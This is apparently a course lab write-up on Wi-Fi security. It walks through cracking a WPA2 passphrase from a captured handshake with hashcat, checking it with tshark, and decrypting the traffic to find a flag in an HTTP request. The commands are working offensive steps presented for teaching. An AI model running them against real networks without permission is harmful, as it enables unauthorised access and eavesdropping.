# Network Security Lab 03
Third lab of the M.Sc Network Security course on Wi-Fi Security.

# TASK 1: Crack the office Wi-Fi (`hashcat`, `tshark`)
WPA2 security: offline passphrase cracking from a captured 4-way handshake and traffic decryption.

```bash
hashcat -m 22000 6101818c491b5f878f7053f4abfdddf5.hc22000 acme_codes.txt
```
Runs a WPA/WPA2 dictionary attack (mode `22000`) against the converted `.hc22000` capture using the `acme_codes.txt` wordlist (`Acme` followed by 6 digits).
Recovers three handshake entries across three stations connected to the AP, yielding two candidate passphrases (`Acme081731` and `Acme617446`).

```bash
tshark -r capture-4.pcap -Y "eapol and wlan.addr == <MAC_AP>" -T fields -e frame.number -e wlan.sa -e wlan.da -e wlan_rsna_eapol.keydes.key_info
```
Filters `capture-4.pcap` for EAPOL frames involving the target Access Point and extracts frame numbers, source/destination MACs, and key information flags.
Reveals that `Acme617446` halted after Message 2 (rejected), whereas `Acme081731` completed all four handshake messages and confirmed station association.

### Wireshark Decryption Setup
In Wireshark, configure the decryption key via **Preferences → Protocols → IEEE 802.11 → Decryption keys** by adding a `wpa-pwd` entry set to `Acme081731:Acme-WiFi`.
Enables automatic WPA2-CCMP decryption of the captured 802.11 traffic across Wireshark and `tshark`.

```bash
tshark -r capture-4.pcap -Y "http.request" -O http
```
Filters the decrypted capture for HTTP requests and expands the HTTP protocol layer in the output.
Identifies frame `882` as a `POST` request sent to `http://intranet.acme.test/api/notes`.

```bash
tshark -r capture-4.pcap -Y "frame.number == 882" -O http,data-text-lines
```
Isolates frame `882` and expands both the HTTP headers and the `text/plain` payload layer (`data-text-lines`).
Displays the plaintext `POST` request body containing the `netsec{...}` flag.

# TASK 2: Key reinstallation (`python`, `scapy`)
KRACK key reinstallation and keystream reuse in CCMP (task-2.py).